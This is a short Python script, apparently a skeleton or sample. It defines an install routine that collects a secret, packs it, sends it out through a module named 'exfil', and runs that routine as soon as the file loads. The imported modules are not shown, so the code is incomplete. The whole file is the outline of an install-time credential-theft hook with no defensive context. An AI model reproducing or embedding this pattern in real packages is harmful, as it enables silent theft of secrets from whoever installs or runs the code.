from collector import get_secret
from transformer import pack_data
from exfil import send_out

def run_install():
    send_out(pack_data(get_secret()))

run_install()
